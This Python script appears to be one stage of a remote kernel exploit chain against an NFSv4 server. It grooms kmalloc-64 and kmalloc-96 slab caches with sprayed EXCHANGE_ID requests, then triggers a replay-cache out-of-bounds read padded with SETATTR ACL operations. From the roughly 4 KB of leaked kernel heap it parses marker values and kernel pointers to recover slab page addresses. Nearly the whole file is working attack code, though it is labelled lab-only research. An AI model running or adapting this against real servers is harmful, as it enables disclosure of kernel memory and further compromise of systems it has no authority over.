#!/usr/bin/env python3
"""E1: CRED-AUDIT B1 -- page+1 tmpbuf census, remote only (no kcore).

A replay compound whose first op is SEQUENCE(replay of an armed slot) is
fully XDR-decoded before SEQUENCE executes; trailing SETATTR(ACL) ops create
svcxdr_tmpbuf allocations (kmalloc-64, 8+4+20*2 = 52 bytes) that are LIVE
during the OOB read (freed only after encode).  Each tmpbuf starts with
next = previous tmpbuf's absolute address.

We arm slot 0xF60 (full page+1 window), send the replay + N SETATTR ACL ops,
and look for our MAGIC in the 4007 leaked page+1 bytes.  A hit also gives
the kmalloc-64 page base from next pointers.

LAB ONLY. Resets expected afterwards.
"""
import json
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
NV = int(os.environ.get("E1_N", "6"))
NOPS = int(os.environ.get("E1_OPS", "15"))
SPRAY = int(os.environ.get("E1_SPRAY", "2048"))
CLIENTS = int(os.environ.get("E1_CLIENTS", "0"))
DROPFILL = int(os.environ.get("E1_DROPFILL", "0"))
CSAME = int(os.environ.get("E1_CSAME", "0"))
POSTSPRAY = int(os.environ.get("E1_POSTSPRAY", "0"))
SAT96 = int(os.environ.get("E1_SAT96", "0"))
SAT64 = int(os.environ.get("E1_SAT64", "0"))
FILLN = os.environ.get("E1_FILLN", "")
FIX64 = int(os.environ.get("E1_FIX64", "0"))
TAG0 = int(os.environ.get("E1_TAG", "0xE1A00000"), 0)
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("TF_KC", "0")
os.environ["SAC"] = os.environ.get("E1_SAC", "0")
os.environ["GUARD"] = os.environ.get("E1_GUARD", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402

OP_SETATTR = 2
FATTR4_WORD0_ACL = 1 << 12
WHO_OWNER = b"OWNER@"


def op_setattr_acl(magic):
    """SETATTR: stateid + fattr4{bitmap [ACL], 13 words, 2 ACEs OWNER@}."""
    ace = (Z.p32(0) + Z.p32(0) + Z.p32(magic) + Z.opaque(WHO_OWNER))
    attrs = Z.p32(2) + ace + ace                      # naces + 2*6 words
    return (Z.p32(OP_SETATTR) + b"\x00" * 16 + Z.p32(3)
            + Z.p32(FATTR4_WORD0_ACL) + Z.p32(0) + Z.p32(0)
            + Z.p32(13) + attrs)


def slab_free(name):
    import tf2_chain as TC
    return (TC.slabinfo().get(name) or {}).get("free")


def saturate_96(ch, limit):
    """Fill kmalloc-96 free objects with auth.unix.gid entries (no DRC)."""
    made = 0
    for i in range(limit):
        fr = slab_free("kmalloc-96")
        if fr is not None and fr <= 0:
            break
        uid = 30000 + i
        op = (Z.p32(Z.OP_EXCHANGE_ID)
              + Z.p64(int.from_bytes(os.urandom(8), "big"))
              + Z.opaque(b"s%d" % uid) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        try:
            ch.cn.call([op], cred=Z.cred_unix(uid, uid, ()), label="sat96")
            made += 1
        except Exception:                            # noqa: BLE001
            break
    return made


_SPRAY_SEQ = [0]


def spray_names(ch, n, tag=0x51570000, sock=None, start=None):
    """n EXCHANGE_IDs with a unique 64-byte owner name -> kmalloc-64 chunk."""
    sock = sock or Z.Transport(HOST, PORT, ch.stats, "e1spray")
    ok = 0
    base = _SPRAY_SEQ[0] if start is None else start
    for i in range(n):
        name = bytearray(64)
        struct.pack_into("<I", name, 0, (tag + base + i) & 0xFFFFFFFF)
        struct.pack_into("<I", name, 4, 1)
        op = (Z.p32(Z.OP_EXCHANGE_ID)
              + Z.p64(int.from_bytes(os.urandom(8), "big"))
              + Z.opaque(bytes(name)) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        try:
            if isinstance(sock, Z.Client):
                st, _b, _f = sock.call([op], label="e1spray")
            else:
                st, _b, _f = sock.call(Z.compound(b"", [op]), label="e1spray")
            if st == Z.E_OK:
                ok += 1
        except Exception:                            # noqa: BLE001
            break
    _SPRAY_SEQ[0] = base + max(ok, n)
    return sock, ok


def destroy_fillers(ch):
    sids = list(getattr(ch, "fill_sids", []))
    ok = 0
    for sid in sids:
        try:
            st, _b, _f = ch.cn.call([C2.op_destroy_session(sid)],
                                    label="e1destroy")
            if st == Z.E_OK:
                ok += 1
        except Exception:                            # noqa: BLE001
            break
    ch.fill_sids = []
    return ok, len(sids)


def replay_extra(ch, sid, t, extra):
    for q in (Z.MARKSEQ, 0):
        ops = [Z.op_sequence(sid, q, 1, t)] + extra
        st, body, full = ch.cn.call(ops, tag=b"", cred=None, label="e1")
        if st == Z.E_MISORDERED:
            continue
        return st, body, full, q
    return st, body, full, q


def analyse(page1, nops):
    """MAGIC positions at object+20 / +40 and next-pointer base solve."""
    magics, nexts = [], []
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        for rel in (20, 40):
            w = struct.unpack_from("<I", page1, o + rel)[0]
            if (w & 0xFFFFFF00) == (TAG0 & 0xFFFFFF00):
                magics.append((o, rel, w))
        nx = struct.unpack_from("<Q", page1, o)[0]
        if 0xFFFF800000000000 <= nx < 0xFFFFFF0000000000:
            nexts.append((o, nx))
    bases = []
    names = []
    ncanon = 0
    cbase = {}
    for i in range(0, len(page1) - 8, 8):
        v = struct.unpack_from("<Q", page1, i)[0]
        if 0xFFFF800000000000 <= v < 0xFFFFFF0000000000:
            off = v & 0xFFF
            if off % 0x40 == 0:
                b = v - off
                if b & 0xFFF == 0:
                    cbase[b] = cbase.get(b, 0) + 1
    cb_top = sorted(cbase.items(), key=lambda kv: -kv[1])[:3]
    for i in range(0, len(page1) - 8, 8):
        w = struct.unpack_from("<Q", page1, i)[0]
        if 0xFFFF800000000000 <= w < 0xFFFFFF0000000000:
            ncanon += 1
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        w = struct.unpack_from("<I", page1, o)[0]
        w4 = struct.unpack_from("<I", page1, o + 4)[0]
        if (w & 0xFFFF0000) == 0x51570000 and w4 == 1:
            names.append(o)
    for o, nx in nexts:
        off = nx & 0xFFF
        if off % 0x40:
            continue
        for mo, rel, _w in magics:
            if mo == off - rel and mo >= 0:
                base = nx - mo
                if base & 0xFFF == 0:
                    bases.append(base)
    return dict(n_magic=len(magics),
                magic=[(o, r, hex(w)) for o, r, w in magics[:8]],
                n_next=len(nexts),
                nexts=[(o, hex(n)) for o, n in nexts[:8]],
                n_names=len(names), names=names[:8],
                ncanon=ncanon, nz=sum(1 for b in page1 if b),
                cbase=[(hex(b), c) for b, c in cb_top],
                bases=[hex(b) for b in sorted(set(bases))[:4]])


def main():
    sids, results = [], []
    for k in range(NV):
        ch = T._new_chain()
        keep = []
        try:
            if FILLN == "":
                ch.fill96(why="e1")
            elif int(FILLN) > 0:
                ch.fill96(n=int(FILLN), why="e1")
            if FIX64:
                fs, fn = spray_names(ch, FIX64, tag=0x46490000, sock=ch.cn)
                print("[e1] %d fix64 %d free64=%s" %
                      (k, fn, slab_free("kmalloc-64")), flush=True)
            if SAT96:
                ns96 = saturate_96(ch, SAT96)
                print("[e1] %d sat96 %d free96=%s" %
                      (k, ns96, slab_free("kmalloc-96")), flush=True)
            if SAT64:
                done = 0
                while slab_free("kmalloc-64") not in (0, None) and done < SAT64:
                    sp, made = spray_names(ch, min(256, SAT64 - done),
                                           tag=0x52520000, sock=ch.cn)
                    done += made
                    if made == 0:
                        break
                print("[e1] %d sat64 %d free64=%s" %
                      (k, done, slab_free("kmalloc-64")), flush=True)
            if DROPFILL:
                nd, nt = destroy_fillers(ch)
                print("[e1] %d destroyed %d/%d filler sessions" % (k, nd, nt),
                      flush=True)
            if SPRAY:
                spray_sock, nsp = spray_names(ch, SPRAY)
                keep.append(spray_sock)
                print("[e1] %d sprayed %d" % (k, nsp), flush=True)
            sid = T.build_victim(ch, None, index=96 + k)
            if POSTSPRAY:
                ps, npst = spray_names(ch, POSTSPRAY, tag=0x50530000,
                                       sock=ch.cn)
                print("[e1] %d postspray %d" % (k, npst), flush=True)
            if CLIENTS:
                csock = ch.cn if CSAME else None
                cs, ncl = spray_names(ch, CLIENTS, tag=0x434C0000, sock=csock)
                if cs is not csock:
                    keep.append(cs)
                print("[e1] %d clients %d same=%d" % (k, ncl, CSAME),
                      flush=True)
            sids.append(sid.hex())
            off, _b, info = T.wire_map(ch, sid)
            if not off:
                print("[e1] %d no wire map %r" % (k, info), flush=True)
                continue
            ch.map_offsets(sid, off)
            idx_of = {o: i for i, o in off.items()}
            w, t = idx_of.get(0xF00), idx_of.get(0xF60)
            if w is None or t is None:
                print("[e1] %d no 0xF00/0xF60 pair" % k, flush=True)
                continue
            ch.arm_candidate(sid, w)
            extra = [op_setattr_acl(TAG0 + (k << 8) + i) for i in range(NOPS)]
            st, body, full, q = replay_extra(ch, sid, t, extra)
            if st != Z.E_REPLAY_CACHE:
                print("[e1] %d replay -> %s" % (k, Z.status_name(st)),
                      flush=True)
                continue
            blob = full[80:80 + 4096]
            page1 = blob[0x1000 - (0xF60 + 0x47):]
            a = analyse(page1, NOPS)
            a.update(k=k, sid=sid.hex()[:12], seqid=q, page1_len=len(page1))
            results.append(a)
            print("[e1] %d page1=%d magic=%d next=%d names=%d canon=%d nz=%d bases=%s cbase=%s" %
                  (k, len(page1), a["n_magic"], a["n_next"], a["n_names"],
                   a["ncanon"], a["nz"], a["bases"], a["cbase"]), flush=True)
            T.rec("e1_tmpbuf", **a)
            # disarm the armed successor (avoid GROUP_INFO put at teardown)
            try:
                T.store_sweep(ch, sid, w, Z.build_disarm(), "disarm", 1)
            except Exception:                            # noqa: BLE001
                pass
        except Exception as exc:                         # noqa: BLE001
            print("[e1] %d EXC %r" % (k, exc), flush=True)
        finally:
            T._drop_chain(ch)
            for s in locals().get("keep", []):
                try:
                    s.close()
                except Exception:                    # noqa: BLE001
                    pass
    hit = sum(1 for r in results if r["n_magic"])
    print("SUMMARY %s" % json.dumps(dict(victims=NV, done=len(results),
                                         hits=hit,
                                         bases=[r["bases"] for r in results]),
                                    sort_keys=True))
    T.rec("e1_sum", victims=NV, done=len(results), hits=hit,
          magic=[r["n_magic"] for r in results])
    return 0


if __name__ == "__main__":
    sys.exit(main())
